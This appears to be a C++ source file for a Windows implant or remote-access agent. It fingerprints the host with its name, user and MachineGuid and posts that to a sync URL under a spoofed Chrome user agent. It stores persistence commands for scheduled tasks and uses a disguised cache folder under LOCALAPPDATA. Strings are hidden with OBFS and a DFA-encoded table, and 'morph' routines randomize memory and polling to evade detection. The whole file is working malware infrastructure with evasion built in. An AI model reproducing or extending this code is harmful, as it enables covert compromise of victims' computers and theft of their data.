#include "agent.h"

#if __has_include("config.h")
#include "config.h"
#elif __has_include("../config.h")
#include "../config.h"
#else
#include "../config.example.h"
#endif

#if __has_include("dfa.inc")
#include "dfa.inc"
#endif

#ifndef AGENT_DFA_ON
#define AGENT_DFA_ON 0
#endif
#ifndef AGENT_NO_TRACES
#define AGENT_NO_TRACES 1
#endif

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

std::string url_encode_form(const std::string& value) {
    static const char* hex = "0123456789ABCDEF";
    std::string out;
    out.reserve(value.size() * 3);
    for (unsigned char c : value) {
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
            c == '-' || c == '_' || c == '.' || c == '~') {
            out.push_back(static_cast<char>(c));
        } else if (c == ' ') {
            out.push_back('+');
        } else {
            out.push_back('%');
            out.push_back(hex[c >> 4]);
            out.push_back(hex[c & 0x0F]);
        }
    }
    return out;
}

std::string json_get_string(const std::string& json, const char* key) {
    if (!key || !*key) {
        return {};
    }
    const std::string needle = std::string("\"") + key + "\":";
    size_t pos = 0;
    while (true) {
        pos = json.find(needle, pos);
        if (pos == std::string::npos) {
            return {};
        }
        if (pos == 0 || json[pos - 1] == '{' || json[pos - 1] == ',' || json[pos - 1] == ' ') {
            break;
        }
        pos += 1;
    }
    pos += needle.size();
    while (pos < json.size() && (json[pos] == ' ' || json[pos] == '\t')) {
        ++pos;
    }
    if (pos >= json.size()) {
        return {};
    }
    if (json[pos] == '"') {
        ++pos;
        std::string out;
        out.reserve(64);
        while (pos < json.size()) {
            char c = json[pos++];
            if (c == '"') {
                break;
            }
            if (c == '\\' && pos < json.size()) {
                char e = json[pos++];
                switch (e) {
                case '"': out.push_back('"'); break;
                case '\\': out.push_back('\\'); break;
                case '/': out.push_back('/'); break;
                case 'b': out.push_back('\b'); break;
                case 'f': out.push_back('\f'); break;
                case 'n': out.push_back('\n'); break;
                case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                default: out.push_back(e); break;
                }
            } else {
                out.push_back(c);
            }
        }
        return out;
    }
    size_t end = pos;
    while (end < json.size() && json[end] != ',' && json[end] != '}' && json[end] != ']') {
        ++end;
    }
    std::string raw = json.substr(pos, end - pos);
    while (!raw.empty() && (raw.back() == ' ' || raw.back() == '\t')) {
        raw.pop_back();
    }
    return raw;
}

bool parse_http_url(const std::wstring& url, bool& https, std::wstring& host, INTERNET_PORT& port, std::wstring& path) {
    https = false;
    host.clear();
    path = L"/";
    port = INTERNET_DEFAULT_HTTP_PORT;

    size_t start = 0;
    const std::wstring httpsPrefix = agent_hidden_w(AGENT_HID_HTTPS);
    const std::wstring httpPrefix = agent_hidden_w(AGENT_HID_HTTP);
    if (url.rfind(httpsPrefix, 0) == 0) {
        https = true;
        port = INTERNET_DEFAULT_HTTPS_PORT;
        start = httpsPrefix.size();
    } else if (url.rfind(httpPrefix, 0) == 0) {
        start = httpPrefix.size();
    } else {
        return false;
    }

    size_t slash = url.find(L'/', start);
    std::wstring authority = slash == std::wstring::npos ? url.substr(start) : url.substr(start, slash - start);
    path = slash == std::wstring::npos ? L"/" : url.substr(slash);
    if (path.empty()) {
        path = L"/";
    }

    size_t colon = authority.find(L':');
    if (colon != std::wstring::npos) {
        host = authority.substr(0, colon);
        port = static_cast<INTERNET_PORT>(std::wcstoul(authority.substr(colon + 1).c_str(), nullptr, 10));
    } else {
        host = authority;
    }
    return !host.empty();
}

std::string json_escape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        switch (c) {
        case '"': out += "\\\""; break;
        case '\\': out += "\\\\"; break;
        case '\b': out += "\\b"; break;
        case '\f': out += "\\f"; break;
        case '\n': out += "\\n"; break;
        case '\r': out += "\\r"; break;
        case '\t': out += "\\t"; break;
        default:
            if (c < 0x20) {
                char buf[8];
                std::snprintf(buf, sizeof(buf), "\\u%04x", c);
                out += buf;
            } else {
                out.push_back(static_cast<char>(c));
            }
        }
    }
    return out;
}

int json_get_int(const std::string& json, const char* key, int fallback) {
    std::string raw = json_get_string(json, key);
    if (raw.empty()) {
        return fallback;
    }
    char* end = nullptr;
    const long v = std::strtol(raw.c_str(), &end, 10);
    if (!end || end == raw.c_str()) {
        return fallback;
    }
    return static_cast<int>(v);
}

std::string current_directory_utf8() {
    DWORD n = GetCurrentDirectoryW(0, nullptr);
    if (n == 0) {
        return {};
    }
    std::wstring buf(n, L'\0');
    DWORD got = GetCurrentDirectoryW(n, buf.data());
    if (got == 0) {
        return {};
    }
    if (got < n) {
        buf.resize(got);
    } else {
        buf.resize(n - 1);
    }
    return wide_to_utf8(buf);
}

bool set_current_directory_utf8(const std::string& path) {
    if (path.empty()) {
        return false;
    }
    return SetCurrentDirectoryW(utf8_to_wide(path).c_str()) != 0;
}

std::string wide_to_utf8(const std::wstring& ws) {
    if (ws.empty()) {
        return {};
    }
    int need = WideCharToMultiByte(CP_UTF8, 0, ws.c_str(), static_cast<int>(ws.size()), nullptr, 0, nullptr, nullptr);
    if (need <= 0) {
        return {};
    }
    std::string out(static_cast<size_t>(need), '\0');
    WideCharToMultiByte(CP_UTF8, 0, ws.c_str(), static_cast<int>(ws.size()), out.data(), need, nullptr, nullptr);
    return out;
}

std::wstring utf8_to_wide(const std::string& s) {
    if (s.empty()) {
        return {};
    }
    int need = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (need <= 0) {
        return {};
    }
    std::wstring out(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()), out.data(), need);
    return out;
}

std::string get_hostname_ascii() {
    wchar_t buf[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD n = MAX_COMPUTERNAME_LENGTH + 1;
    if (!GetComputerNameW(buf, &n)) {
        return OBFS("host");
    }
    return wide_to_utf8(std::wstring(buf, n));
}

std::string get_username_ascii() {
    wchar_t buf[256] = {};
    DWORD n = static_cast<DWORD>(std::size(buf));
    if (!GetUserNameW(buf, &n) || n == 0) {
        return OBFS("user");
    }
    if (n > 0 && buf[n - 1] == L'\0') {
        --n;
    }
    return wide_to_utf8(std::wstring(buf, n));
}

std::string get_os_label() {
    return OBFS("Windows");
}

std::string get_machine_guid() {
    HKEY hk = nullptr;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Microsoft\\Cryptography", 0, KEY_READ | KEY_WOW64_64KEY, &hk) != ERROR_SUCCESS) {
        return {};
    }
    char buf[128] = {};
    DWORD sz = sizeof(buf) - 1;
    DWORD type = 0;
    LONG rc = RegQueryValueExA(hk, "MachineGuid", nullptr, &type, reinterpret_cast<LPBYTE>(buf), &sz);
    RegCloseKey(hk);
    if (rc != ERROR_SUCCESS || type != REG_SZ || sz == 0) {
        return {};
    }
    std::string guid(buf, sz > 0 && buf[sz - 1] == '\0' ? sz - 1 : sz);
    std::string host = get_hostname_ascii();
    DWORD vol = 0;
    GetVolumeInformationA("C:\\", nullptr, 0, &vol, nullptr, nullptr, nullptr, 0);
    char extra[48] = {};
    std::snprintf(extra, sizeof(extra), "-%08X", (unsigned)vol);
    if (!host.empty()) {
        guid += "-";
        for (char c : host) {
            if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-') {
                guid += c;
            }
        }
    }
    guid += extra;
    if (guid.size() > 64) {
        guid.resize(64);
    }
    return guid;
}

#if !AGENT_DFA_ON
static std::string agent_hidden_fallback(int id) {
    switch (id) {
    case AGENT_HID_SYNC:
        return AGENT_SYNC_URL;
    case AGENT_HID_UA:
        return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36";
    case AGENT_HID_FORM:
        return "Content-Type: application/x-www-form-urlencoded\r\nAccept-Encoding: identity\r\nConnection: Close\r\n";
    case AGENT_HID_POST:
        return "POST";
    case AGENT_HID_SCH1:
        return "schtasks /Create /TN \"";
    case AGENT_HID_SCH2:
        return "\" /TR \"";
    case AGENT_HID_SCH3:
        return "\" /SC ONLOGON /RL LIMITED /F";
    case AGENT_HID_SCHD1:
        return "schtasks /Delete /TN \"";
    case AGENT_HID_SCHD2:
        return "\" /F";
    case AGENT_HID_ENV_APPDATA:
        return "LOCALAPPDATA";
    case AGENT_HID_CACHE_DIR:
        return "\\Microsoft\\Windows\\Caches";
    case AGENT_HID_HTTP:
        return "http://";
    case AGENT_HID_HTTPS:
        return "https://";
    default:
        return {};
    }
}
#endif

#if AGENT_DFA_ON
static std::string agent_dfa_one(const AgentDfaRec& rec) {
    std::string o;
    o.reserve(rec.len);
    unsigned st = rec.start;
    for (unsigned i = 0; i < rec.len; ++i) {
        if (st >= rec.ns) {
            break;
        }
        const unsigned char mix = static_cast<unsigned char>(
            static_cast<unsigned>(st) * rec.mix_a + rec.mix_b);
        o.push_back(static_cast<char>(rec.outv[st] ^ mix));
        const unsigned bit = (static_cast<unsigned>(rec.tape[i >> 3]) >> (i & 7u)) & 1u;
        st = bit ? rec.n1[st] : rec.n0[st];
    }
    return o;
}
#endif

std::string agent_hidden_a(int id) {
#if AGENT_DFA_ON
    if (id >= 0 && id < static_cast<int>(AGENT_DFA_COUNT)) {
        return agent_dfa_one(AGENT_DFA_TAB[id]);
    }
    return {};
#else
    return agent_hidden_fallback(id);
#endif
}

std::wstring agent_hidden_w(int id) {
    return utf8_to_wide(agent_hidden_a(id));
}

void agent_morph_runtime(AgentConfig& cfg) {
    if (!cfg.runtime_morph) {
        return;
    }
    unsigned seed = 0;
    for (char c : cfg.morph_seed) {
        seed = seed * 131u + static_cast<unsigned char>(c);
    }
    sys_refresh();
    agent_oep_unlock();
    const DWORD tick = GetTickCount();
    const unsigned rel = sys_reloc_mix(seed ^ tick);
    const unsigned r = sys_morph_exec(seed, tick);
    const unsigned r2 = sys_morph_exec(seed ^ rel, tick ^ 0xA5A5u);
    const unsigned expect = sys_morph_expect(seed, tick);
    unsigned key = r ^ r2 ^ seed ^ tick ^ rel;
    if (r != expect) {
        key ^= expect;
    }
    void* scratch = nullptr;
    if (sys_alloc(&scratch, 0x1000, PAGE_READWRITE) >= 0 && scratch) {
        auto* b = static_cast<unsigned*>(scratch);
        *b = key ^ rel;
        ULONG old = 0;
        sys_protect(scratch, 0x1000, PAGE_READONLY, &old);
        key ^= *b;
        sys_protect(scratch, 0x1000, PAGE_READWRITE, &old);
        std::memset(scratch, 0, 0x1000);
        sys_free(scratch);
    }
    agent_spin(16u + (r & 0x7Fu));
    agent_morph_scatter(key);
    unsigned mixed = agent_morph_mix(key);
    mixed ^= agent_morph_cfg(mixed);
    mixed ^= sys_reloc_mix(mixed);
    if (cfg.poll_ms_base == 0) {
        cfg.poll_ms_base = cfg.poll_ms ? cfg.poll_ms : 2000;
    }
    unsigned span = 400u + (r % 401u);
    unsigned next = cfg.poll_ms_base + (mixed % (span + 1u));
    if (next < 400) {
        next = 400;
    }
    if (next > 4000) {
        next = 4000;
    }
    cfg.poll_ms = next;
    sys_sleep_ms(1 + (r & 7u));
}

int agent_morph_selftest() {
    if (!sys_ready()) {
        return 2;
    }
    sys_refresh();
    agent_oep_unlock();
    (void)sys_reloc_mix(0x51A3C70Du);
    unsigned fails = 0;
    for (unsigned i = 0; i < 48; ++i) {
        const unsigned var = i & 3u;
        const unsigned seed = 0xA1100000u + i * 100u + var;
        const unsigned tick = 0x2040u + i * 32u;
        if (sys_morph_exec(seed, tick) != sys_morph_expect(seed, tick)) {
            ++fails;
        }
    }
    AgentConfig cfg;
    cfg.runtime_morph = true;
    cfg.poll_ms = 2000;
    cfg.poll_ms_base = 0;
    cfg.morph_seed = OBFS("probe");
    agent_morph_runtime(cfg);
    if (cfg.poll_ms_base != 2000) {
        return 4;
    }
    if (cfg.poll_ms < 400 || cfg.poll_ms > 4000) {
        return 5;
    }
    return fails ? 1 : 0;
}

bool agent_load_config(int argc, wchar_t** argv, AgentConfig& cfg) {
    cfg.sync_url = utf8_to_wide(agent_hidden_a(AGENT_HID_SYNC));
    cfg.poll_ms = AGENT_POLL_MS;
    cfg.max_output = AGENT_MAX_OUTPUT;
    cfg.agent_id = AGENT_ID_SEED;
    cfg.build_tag = AGENT_BUILD_TAG;
    cfg.morph_seed = AGENT_MORPH_SEED;
    cfg.obfuscate = AGENT_OBFUSCATE != 0;
    cfg.runtime_morph = AGENT_RUNTIME_MORPH != 0;
    cfg.autostart = AGENT_AUTOSTART != 0;

    for (int i = 1; i < argc; ++i) {
        if (!argv[i]) {
            continue;
        }
        std::wstring arg = argv[i];
        if (arg.rfind(L"--sync=", 0) == 0) {
            cfg.sync_url = arg.substr(7);
        } else if (arg.rfind(L"--id=", 0) == 0) {
            cfg.agent_id = wide_to_utf8(arg.substr(5));
        } else if (arg == L"--morph-selftest" || arg == L"/morph-selftest") {
            cfg.selftest = true;
        }
    }
    if (!cfg.selftest) {
        const wchar_t* cl = GetCommandLineW();
        if (cl && wcsstr(cl, L"--morph-selftest")) {
            cfg.selftest = true;
        }
    }
    if (!cfg.selftest) {
        wchar_t ev[8] = {};
        if (GetEnvironmentVariableW(L"AGENT_MORPH_SELFTEST", ev, 8) > 0 && ev[0] == L'1') {
            cfg.selftest = true;
        }
    }
    if (!cfg.selftest) {
        agent_id_ensure(cfg);
    }
    return cfg.selftest || !cfg.sync_url.empty();
}
